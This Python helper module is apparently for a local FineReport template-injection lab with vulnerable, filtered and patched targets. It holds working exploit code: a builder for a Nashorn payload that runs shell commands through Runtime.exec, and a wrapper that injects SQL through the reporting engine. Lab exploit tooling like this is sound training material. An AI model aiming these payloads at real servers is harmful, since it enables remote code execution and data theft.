"""帆软模板注入靶场的公共小工具，只用标准库。

发 HTTP 用 urllib，解析回显用正则，不装任何第三方包。
和仓库里 gopher / log4shell 那几套 poc 是同一个路子。
"""

import re
import urllib.error
import urllib.parse
import urllib.request

VULN = "http://127.0.0.1:19180"      # vuln，无过滤
FILTERED = "http://127.0.0.1:19181"  # 天真黑名单
PATCHED = "http://127.0.0.1:19182"   # ClassFilter + SQL 只读

FLAG_RE = re.compile(r"FLAG\{[^}]*\}")


def report(base, param, name="sales", timeout=20):
    """把 param 送进报表模板，返回服务端回显的各个字段。

    关键点：模板里是 ${param}，服务端做的是字符串替换，所以传入的
    param 本身就是表达式源码 —— 不要自己再套一层 ${}。
    """
    url = base + "/report?" + urllib.parse.urlencode({"name": name, "param": param})
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            body = r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
    except OSError as e:
        body = "ERR: %s" % e
    return parse(body)


def parse(body):
    fields = {}
    for key in ("label", "mode", "name", "param"):
        m = re.search(r"^%s=([^\n]*)" % key, body, re.M)
        if m:
            fields[key] = m.group(1)

    # rendered 是响应的最后一个字段，值本身是多行 XML 模板。
    # 不能只取第一行 —— flag 在模板中间的单元格里，取一行就全截没了。
    i = body.find("\nrendered=")
    if i >= 0:
        fields["rendered"] = body[i + len("\nrendered="):].rstrip("\n")
    else:
        fields["rendered"] = ""

    fields["_raw"] = body
    return fields


def find_flag(text):
    m = FLAG_RE.search(text)
    return m.group(0) if m else None


def cell(rendered):
    """从渲染后的模板里只取最后一个单元格的值。

    整份 XML 有二十多行，每关都打出来只会刷屏。真正有意义的
    是 ${...} 所在的那个单元格被算成了什么，取它即可。
    """
    cells = re.findall(r"<O>(.*?)</O>", rendered or "", re.S)
    return cells[-1].strip() if cells else (rendered or "").strip()


def js_exec(cmd):
    """生成一段 Nashorn 表达式：执行命令并把 stdout 回显出来。

    用 Scanner(InputStream).next() 读全部输出。FLAG 里没有空格，
    默认按空白分割的 next() 正好返回整个 flag，省掉 useDelimiter("\\A")
    那种多层转义的麻烦（在 SQL 字符串里嵌 JS 时尤其容易写错）。
    """
    return ('new (Java.type("java.util.Scanner"))('
            'Java.type("java.lang.Runtime").getRuntime().exec("%s").getInputStream()'
            ').next()' % cmd)


def sql(statement, base=VULN):
    """通过表达式注入调用帆软内置 SQL("FRDemo", ...) 函数。

    statement 里带 JS payload 时会有双引号，先转成 Java 字符串字面量
    能接受的 \\" 形式。SQL 自身的单引号不要动，那是 SQL 字符串的边界。
    """
    escaped = statement.replace("\\", "\\\\").replace('"', '\\"')
    return report(base, 'SQL("FRDemo", "%s")' % escaped)


def get(url, timeout=15):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except OSError as e:
        return 0, str(e)
